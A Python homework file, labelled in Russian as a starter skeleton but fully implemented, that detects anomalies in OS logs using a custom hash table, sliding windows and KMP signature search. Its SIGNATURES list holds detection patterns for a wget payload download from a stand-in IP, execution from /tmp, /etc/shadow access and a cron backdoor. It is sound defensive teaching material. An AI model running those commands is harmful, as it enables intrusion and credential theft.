#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3. Обнаружение аномалий в журналах событий ОС (кейс ГК «Астра») — стартовая заготовка.

Заготовка — это каркас, а не решение: заполните все TODO самостоятельно
в соответствии с КИМ-03 и правилами использования генеративного ИИ
(docs/ai-verification.md).

Журнал — CSV со строками «timestamp;process;event_type;details», где
timestamp — время события в секундах от начала журнала (число с плавающей
точкой), строки упорядочены по времени. Журнал и файл-ответ своего варианта:
    python ../scripts/generate_data.py --variant N --only logs

Запуск: python dz03-log-anomalies-starter.py --variant N --log <журнал.csv> --answers <ответ.csv>
"""
from __future__ import annotations

import argparse
import random
import statistics
import time
from collections import Counter

# Запись журнала: (timestamp, process, event_type, details)
Record = tuple[float, str, str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд (фиксирована КИМ-03)

# ---------------------------------------------------------------------------
# 1. Хеш-таблица с цепочечным хешированием (переносится из ЛР 8)
# ---------------------------------------------------------------------------


class HashTable:
    """Хеш-таблица «ключ → значение» с цепочками (собственная, из ЛР 8).

    Инварианты (проверяются в self_check): каждый ключ лежит в цепочке
    своего бакета; число элементов равно сумме длин цепочек.
    """

    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    def _index(self, key: object) -> int:
        """Индекс бакета для ключа (ключи — кортежи строк). Сложность: O(|key|)."""
        h = 0
        for part in key:
            for char in part:
                h = (h * 31 + ord(char)) & 0xFFFFFFFF
            h = (h * 31) & 0xFFFFFFFF
        return h % self.capacity

    def put(self, key: object, value: object) -> None:
        """Вставка или обновление; при переполнении — рехеширование.

        Амортизированная сложность: O(1) при ограниченной длине ключа (обосновать в отчёте).
        """
        bucket = self.buckets[self._index(key)]
        for i, (existing, _) in enumerate(bucket):
            if existing == key:
                bucket[i] = (key, value)
                return
        bucket.append((key, value))
        self.size += 1
        if self.size * 4 > self.capacity * 3:
            entries = self.items()
            self.capacity *= 2
            self.buckets = [[] for _ in range(self.capacity)]
            for entry in entries:
                self.buckets[self._index(entry[0])].append(entry)

    def get(self, key: object, default: object = None) -> object:
        """Значение по ключу либо default. Ожидаемая сложность: O(1) при ограниченной длине ключа."""
        for existing, value in self.buckets[self._index(key)]:
            if existing == key:
                return value
        return default

    def items(self) -> list[tuple[object, object]]:
        """Все пары (ключ, значение) — для сверки с эталоном (dict/Counter)."""
        return [entry for bucket in self.buckets for entry in bucket]


# ---------------------------------------------------------------------------
# 2. Этапы детектора аномалий
# ---------------------------------------------------------------------------


def parse_log(path: str) -> list[Record]:
    """Чтение журнала CSV «timestamp;process;event_type;details».

    Возвращает список записей (float, str, str, str) в порядке файла.
    Поле details может содержать любые символы, кроме «;» и перевода строки.
    """
    import csv
    from datetime import datetime

    records = []
    with open(path, encoding="utf-8-sig", newline="") as stream:
        reader = csv.DictReader(stream, delimiter=";")
        for row in reader:
            timestamp = row["timestamp"]
            try:
                seconds = float(timestamp)
            except ValueError:
                stamp = datetime.fromisoformat(timestamp)
                seconds = (stamp - datetime(1970, 1, 1)).total_seconds()
            records.append(
                (seconds, row["process"], row["event_type"], row["details"])
            )
    return records


def event_frequencies(records: list[Record]) -> HashTable:
    """Частоты типов событий по процессам: ключ (process, event_type) → счётчик.

    Реализуется ТОЛЬКО на собственной HashTable (не dict/Counter).
    Сложность подсчёта по журналу из n записей: O(n) в среднем.
    """
    frequencies = HashTable()
    for _, process, event_type, _ in records:
        key = (process, event_type)
        frequencies.put(key, frequencies.get(key, 0) + 1)
    return frequencies


def burst_windows(records: list[Record], event_type: str,
                  window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Всплесковые аномалии: окна [t; t + window), где событий заданного типа
    больше threshold.

    Контракт (ему же следует наивный эталон _naive_burst_windows): левой
    границей окна поочерёдно берётся каждое событие типа event_type; если
    число таких событий в окне превышает threshold, в результат добавляется
    (t_начала, t_конца, счётчик). Журнал упорядочен по времени.

    Реализовать за ОДИН проход методом двух указателей. Сложность: O(n).
    """
    times = [t for t, _, event, _ in records if event == event_type]
    result = []
    right = 0
    left = 0
    while left < len(times):
        start = times[left]
        end = start + window
        right = max(right, left)
        while right < len(times) and times[right] < end:
            right += 1
        count = right - left
        repeat = left + 1
        while repeat < len(times) and times[repeat] == start:
            repeat += 1
        if count > threshold:
            result.extend([(start, end, count)] * (repeat - left))
        left = repeat
    return result


def find_all(text: str, pattern: str) -> list[int]:
    """Все вхождения pattern в text, включая перекрывающиеся.

    Реализуется алгоритмом из ЛР 7 — КМП или Бойер–Мур; выбор обосновать
    в отчёте (длины сигнатур, размер алфавита, характер текста).
    Ожидаемая сложность: O(len(text) + len(pattern)).
    """
    if not pattern or len(pattern) > len(text):
        return []

    pi = [0] * len(pattern)
    matched = 0
    for i in range(1, len(pattern)):
        while matched and pattern[i] != pattern[matched]:
            matched = pi[matched - 1]
        if pattern[i] == pattern[matched]:
            matched += 1
        pi[i] = matched

    matches = []
    matched = 0
    for i, char in enumerate(text):
        while matched and char != pattern[matched]:
            matched = pi[matched - 1]
        if char == pattern[matched]:
            matched += 1
            if matched == len(pattern):
                matches.append(i - matched + 1)
                matched = pi[matched - 1]
    return matches


def find_signatures(records: list[Record],
                    signatures: list[str]) -> list[tuple[int, str, int]]:
    """Сигнатурные аномалии: вхождения сигнатур в поле details.

    Возвращает список (номер строки журнала с нуля, сигнатура, позиция
    вхождения в details), в порядке просмотра журнала. Использует find_all.
    """
    matches = []
    for i, (_, _, _, details) in enumerate(records):
        for signature in signatures:
            for pos in find_all(details, signature):
                matches.append((i, signature, pos))
    return matches


def load_answer_positions(path: str) -> set[int]:
    """Чтение файла-ответа генератора: номера строк журнала с внедрёнными
    аномалиями (для итоговой верификации детектора, не для разработки!)."""
    import json

    with open(path, encoding="utf-8-sig") as stream:
        answers = json.load(stream)
    positions = set()
    for burst in answers["bursts"]:
        positions.update(range(burst["start_index"], burst["end_index"] + 1))
    for signature in answers["signatures"]:
        positions.update(signature["indices"])
    return positions


def detector_metrics(found_lines: set[int],
                     answer_lines: set[int]) -> tuple[float, float]:
    """Точность и полнота детектора по файлу-ответу.

    precision = TP / (TP + FP), recall = TP / (TP + FN); при пустом
    множестве found_lines точность считается равной 0.0 (аналогично
    полнота при пустом answer_lines). Возвращает (precision, recall).
    """
    true_positives = len(found_lines & answer_lines)
    precision = true_positives / len(found_lines) if found_lines else 0.0
    recall = true_positives / len(answer_lines) if answer_lines else 0.0
    return precision, recall


# ---------------------------------------------------------------------------
# 3. Наивные эталоны для сверки (шаг 3 методики верификации)
# ---------------------------------------------------------------------------


def _naive_substring_positions(text: str, pattern: str) -> list[int]:
    """Эталон для поиска сигнатур: все вхождения через str.find (с перекрытиями)."""
    positions: list[int] = []
    start = 0
    while True:
        i = text.find(pattern, start)
        if i == -1:
            return positions
        positions.append(i)
        start = i + 1


def _naive_burst_windows(records: list[Record], event_type: str,
                         window: float, threshold: int) -> list[tuple[float, float, int]]:
    """Наивный эталон окон: двойной цикл O(k²) — только для сверки на малых данных."""
    times = [t for (t, _p, e, _d) in records if e == event_type]
    result: list[tuple[float, float, int]] = []
    for t0 in times:
        cnt = sum(1 for t in times if t0 <= t < t0 + window)
        if cnt > threshold:
            result.append((t0, t0 + window, cnt))
    return result


# ---------------------------------------------------------------------------
# 4. Репрезентативные тесты и инварианты (шаги 1–3 методики верификации)
# ---------------------------------------------------------------------------


def self_check() -> None:
    """Граничные и типовые случаи + сверка с эталонами из стандартной библиотеки."""
    # --- хеш-таблица: граничные случаи и сверка с dict ---
    ht = HashTable()
    assert ht.get(("sshd", "AUTH_FAIL")) is None      # отсутствующий ключ
    ht.put(("sshd", "AUTH_FAIL"), 1)
    ht.put(("sshd", "AUTH_FAIL"), 2)                  # обновление, а не дубль
    assert ht.get(("sshd", "AUTH_FAIL")) == 2
    assert len(ht.items()) == 1
    rng = random.Random(0)
    reference: dict = {}
    ht2 = HashTable()
    for _ in range(500):                              # сверка с эталоном dict
        key = (f"proc{rng.randint(0, 9)}", f"ev{rng.randint(0, 4)}")
        value = rng.randint(0, 100)
        reference[key] = value
        ht2.put(key, value)
    assert sorted(ht2.items()) == sorted(reference.items())

    # --- частоты: пустой журнал и сверка с collections.Counter ---
    assert event_frequencies([]).items() == []
    demo: list[Record] = [
        (0.0, "init", "START", "boot sequence"),
        (1.5, "sshd", "AUTH_FAIL", "invalid password for root"),
        (2.0, "sshd", "AUTH_FAIL", "invalid password for admin"),
        (3.2, "cron", "EXEC", "job=backup"),
    ]
    ref = Counter((p, e) for (_t, p, e, _d) in demo)
    assert sorted(event_frequencies(demo).items()) == sorted(ref.items())

    # --- скользящее окно: граничные случаи и сверка с наивным эталоном ---
    assert burst_windows([], "AUTH_FAIL", WINDOW, 3) == []
    burst = [(float(i), "sshd", "AUTH_FAIL", "x") for i in range(6)]      # всплеск
    quiet = [(100.0 + 20.0 * i, "sshd", "AUTH_FAIL", "x") for i in range(4)]  # редкие
    events = burst + quiet
    assert burst_windows(events, "AUTH_FAIL", WINDOW, 4) == \
        _naive_burst_windows(events, "AUTH_FAIL", WINDOW, 4)
    assert burst_windows(quiet, "AUTH_FAIL", WINDOW, 1) == []             # не всплеск

    # --- поиск сигнатур: перекрытия, отсутствие вхождений, сверка с str.find ---
    text = "abababa segfault at 0xdead segfault"
    for pattern in ("aba", "segfault", "нет такой строки", "a"):
        assert find_all(text, pattern) == _naive_substring_positions(text, pattern)
    rec: list[Record] = [(0.0, "kernel", "MSG", text)]
    assert [(0, "segfault", 8), (0, "segfault", 27)] == find_signatures(rec, ["segfault"])

    # --- метрики детектора: типовой случай и пустые множества ---
    precision, recall = detector_metrics({1, 2, 3}, {2, 3, 4})
    assert abs(precision - 2 / 3) < 1e-9 and abs(recall - 2 / 3) < 1e-9
    assert detector_metrics(set(), {1}) == (0.0, 0.0)  # детектор ничего не нашёл
    print("self_check: OK")


# ---------------------------------------------------------------------------
# 5. Бенчмарк этапов детектора (методика — docs/reproducibility.md)
# ---------------------------------------------------------------------------

REPEATS = 5


BURST_TYPES = ('login', 'net_conn', 'exec')
THRESHOLD = 5
SIGNATURES = [
    'cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin',
    'cmd=chmod +x /tmp/.cache.bin',
    'cmd=/tmp/.cache.bin',
    'path=/etc/shadow',
    'target=root method=sudo-misconfig',
    'path=/etc/cron.d/backdoor',
]


def find_all_bursts(records: list[Record]) -> dict[str, list[tuple[float, float, int]]]:
    return {
        event: burst_windows(records, event, WINDOW, THRESHOLD)
        for event in BURST_TYPES
    }

def bench(fn, *args) -> float:
    """Медиана времени выполнения fn(*args) по REPEATS запускам, с прогревом."""
    fn(*args)  # прогрев — не учитывается
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)


def run_benchmarks(records: list[Record]) -> None:
    """Замеры этапов детектора на префиксах журнала разного размера."""
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]
    for n in sizes:
        prefix = records[:n]
        print(f"\nn={n}:")
        print(f"  частоты:    t={bench(event_frequencies, prefix):.6f} c")
        window_time = bench(find_all_bursts, prefix)
        print(f"  окно {WINDOW:.0f} c:   t={window_time:.6f} c")
        print(f"  сигнатуры:  t={bench(find_signatures, prefix, SIGNATURES):.6f} c")
    # График и оценка сложности приведены в report/README.md.


# ---------------------------------------------------------------------------
# 6. Точка входа
# ---------------------------------------------------------------------------


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, required=True, help="номер варианта")
    ap.add_argument("--log", help="путь к CSV-журналу (generate_data.py --only logs)")
    ap.add_argument("--answers", help="путь к файлу-ответу с позициями аномалий")
    args = ap.parse_args()
    seed = 30 + args.variant  # единый seed варианта (docs/reproducibility.md)
    random.seed(seed)
    self_check()
    if args.log:
        records = parse_log(args.log)
        run_benchmarks(records)
        from bisect import bisect_left

        frequencies = event_frequencies(records)
        assert dict(frequencies.items()) == Counter((p, e) for _, p, e, _ in records)
        print(f"Частоты: {frequencies.size} ключей, сверка с Counter: OK")
        signals = find_signatures(records, SIGNATURES)
        found_lines = {i for i, _, _ in signals}
        for i, signature, offset in signals:
            print(f"Сигнатура: строка={i}, позиция={offset}, шаблон={signature!r}")

        for event, windows in find_all_bursts(records).items():
            events = [(t, i) for i, (t, _, e, _) in enumerate(records) if e == event]
            times = [t for t, _ in events]
            print(f"Всплески {event}: {len(windows)} окон")
            covered_until = 0
            for start, end, count in windows:
                left = bisect_left(times, start)
                right = bisect_left(times, end)
                first, last = events[left][1], events[right - 1][1]
                print(f"  строки={first}–{last}, начало={start:.3f}, "
                      f"конец={end:.3f}, событий={count}")
                for j in range(max(left, covered_until), right):
                    found_lines.add(events[j][1])
                covered_until = right

        if args.answers:
            answers = load_answer_positions(args.answers)
            precision, recall = detector_metrics(found_lines, answers)
            tp = len(found_lines & answers)
            fp = len(found_lines - answers)
            fn = len(answers - found_lines)
            print(f"TP={tp}, FP={fp}, FN={fn}")
            print(f"precision={precision:.6f}, recall={recall:.6f}")
            print(f"Ложные срабатывания (первые 20): {sorted(found_lines - answers)[:20]}")
            print(f"Пропуски (первые 20): {sorted(answers - found_lines)[:20]}")


if __name__ == "__main__":
    main()
